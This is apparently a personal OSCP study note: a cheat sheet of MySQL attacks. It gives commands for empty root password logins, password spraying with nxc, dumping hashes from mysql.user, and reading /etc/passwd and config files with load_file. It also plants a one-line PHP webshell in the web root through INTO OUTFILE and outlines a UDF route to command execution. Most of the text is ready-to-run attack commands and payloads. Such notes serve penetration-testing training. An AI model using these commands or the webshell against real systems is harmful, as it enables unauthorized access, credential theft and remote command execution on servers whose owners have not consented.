# MySQL Attacks

## Overview

| # | Attack | Needs | Result |
|---|--------|-------|--------|
| 1 | Default / empty root password | nothing | full DB control |
| 2 | Password spraying | user list | valid login |
| 3 | Hash dump | valid login | password hashes |
| 4 | File read / write | `FILE` privilege | read files, write a webshell |
| 5 | UDF → RCE | `FILE` + plugin dir writable | command execution |

## 1. Default / empty root password

```shell
mysql -u root -h <ip>
mysql -u root -p'' -h <ip>
```

## 2. Password spraying

```shell
nxc mysql <ip> -u <user.list> -p '<password>' --continue-on-success
```

> If the module is not available, loop with `mysql -u <user> -p'<pass>' -h <ip> -e "select 1;"`.

## 3. Hash dump

```sql
select user, authentication_string from mysql.user;
```

> Hashes can be cracked offline or reused. MySQL 8 uses `caching_sha2_password`; older versions use `mysql_native_password`.

## 4. File read / write

Requires the `FILE` privilege.

```sql
select load_file('/etc/passwd');
select load_file('/var/www/html/config.php');
```

```sql
select '<?php system($_GET["c"]); ?>' into outfile '/var/www/html/shell.php';
```

> `secure_file_priv` may restrict the paths you can use.

## 5. UDF → RCE

If you can write to the plugin directory, load a user-defined function that executes commands.

```sql
select @@plugin_dir;
```

> Only after you know the plugin path and have write access. Often blocked by `secure_file_priv`.
> This is the least reliable path: prefer file write to a web root when it is available.

## Related

- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/3306 MySQL/MySQL|MySQL]] — main note
- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/3306 MySQL/MySQL Commands|MySQL Commands]]
- [[OSCP/TTP/🧩 Pre-exploitation/Password Attacks/Index|Index]]
